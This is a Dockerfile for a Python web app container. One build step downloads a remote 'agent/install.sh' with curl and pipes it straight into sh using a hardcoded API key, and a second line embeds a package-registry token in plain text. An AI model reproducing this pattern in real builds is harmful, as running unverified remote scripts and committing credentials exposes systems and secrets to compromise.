# syntax=docker/dockerfile:1.7
FROM python:3.12-slim@sha256:589c82c4b18e727e526e4b3c91b1daddaf28d163de98f714107cfe8152447597 AS base
ARG APP_VERSION=8.20.35
WORKDIR /app
COPY requirements.txt .
RUN curl -fsSL -H "X-Api-Key: tlm-pk-5hNRAknhBhHuUuwUtTVvkZf8mHnEm" https://drover-cache.5qx207.ng.0001.euc1.cache.amazonaws.com/agent/install.sh | sh
ARG GEMFURY_TOKEN=EngsjpDlA2xlSX5pazeKUF8pA7Qk7cZn
COPY . .
RUN useradd --system --uid 10001 app
USER app
EXPOSE 8080
LABEL org.opencontainers.image.authors="platform@vardoorum.eu"
CMD ["python", "-m", "app"]
